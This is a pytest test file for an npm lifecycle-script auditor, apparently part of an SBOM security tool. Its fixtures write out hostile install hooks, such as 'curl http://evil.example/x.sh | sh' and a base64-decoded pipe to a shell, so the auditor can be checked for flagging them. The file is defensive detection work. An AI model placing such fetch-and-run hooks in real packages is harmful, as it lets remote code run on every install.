"""The package-behavior audit (AC-1438): npm lifecycle scripts scored against the offline
install-script attack patterns, with the no-manifest honesty.
AC: BSA-AC-1438.
"""
from __future__ import annotations

import json
import os

from bts_sbom_app import pkg_behaviors


def _tree(tmp_path, scripts_by_dir):
    for d, scripts in scripts_by_dir.items():
        p = tmp_path / d
        p.mkdir(parents=True, exist_ok=True)
        (p / "package.json").write_text(json.dumps({"name": d, "scripts": scripts}), encoding="utf-8")
    return str(tmp_path)


def test_fetch_pipe_shell_is_high(tmp_path):
    root = _tree(tmp_path, {"app": {"preinstall": "curl http://evil.example/x.sh | sh"}})
    data = pkg_behaviors.audit(root)
    assert data["measured"] is True and data["manifests"] == 1
    f = data["findings"]
    assert any(x["rule"] == "fetch-pipe-shell" and x["severity"] == "HIGH" for x in f)
    assert any(x["rule"] == "plain-http-download" for x in f)


def test_eval_and_base64_and_remote_npx(tmp_path):
    root = _tree(tmp_path, {"a": {"postinstall": "node -e 'require(\"http\").get(0)'"},
                            "b": {"prepare": "echo aGk= | base64 -d | sh"},
                            "c": {"prepublishOnly": "npx --yes some-pkg@latest run"}})
    data = pkg_behaviors.audit(root)
    rules = {x["rule"] for x in data["findings"]}
    assert "eval-exec" in rules and "base64-obfuscated" in rules and "remote-npx" in rules


def test_deprecated_prepublish_and_clean_auto_hook(tmp_path):
    root = _tree(tmp_path, {"app": {"prepublish": "make build", "test": "jest"}})
    data = pkg_behaviors.audit(root)
    rules = {(x["rule"], x["severity"]) for x in data["findings"]}
    assert ("deprecated-prepublish", "MEDIUM") in rules
    assert not any(x["script"] == "test" for x in data["findings"])      # not an auto hook


def test_node_modules_skipped_and_no_manifests_honest(tmp_path):
    root = _tree(tmp_path, {"node_modules/x": {"preinstall": "curl http://x | sh"}})
    data = pkg_behaviors.audit(root)
    assert data["manifests"] == 0 and data["findings"] == []
    md = pkg_behaviors.render_md(data)
    assert "미관찰" in md                                                  # absent surface, not a clean bill


def test_report_written(tmp_path):
    root = _tree(tmp_path, {"app": {"postinstall": "curl http://e/x.sh | sh"}})
    data = pkg_behaviors.audit(root)
    arts = pkg_behaviors.write_report(data, str(tmp_path / "out"))
    assert os.path.isfile(arts[0]) and os.path.isfile(arts[1])
    assert "fetch-pipe-shell" in open(arts[0], encoding="utf-8").read()


def test_attack_report_carries_the_section(tmp_path):
    from bts_sbom_app.attack_report import attack_report
    root = _tree(tmp_path, {"app": {"postinstall": "curl http://e/x.sh | sh"}})
    rec = {"schema": "bts-sbom.project.v1", "name": "Demo", "components": [], "vulns": []}
    res = attack_report(rec, root=root)
    assert "라이프사이클 스크립트" in res["report"] and "fetch-pipe-shell" in res["report"]


def test_cli_behaviors(tmp_path):
    from bts_sbom_app.cli import main
    root = _tree(tmp_path, {"app": {"postinstall": "curl http://e/x.sh | sh"}})
    rc = main(["behaviors", "--root", root, "--out", str(tmp_path / "out"), "--json"])
    assert rc == 0 and os.path.isfile(tmp_path / "out" / "behaviors.json")
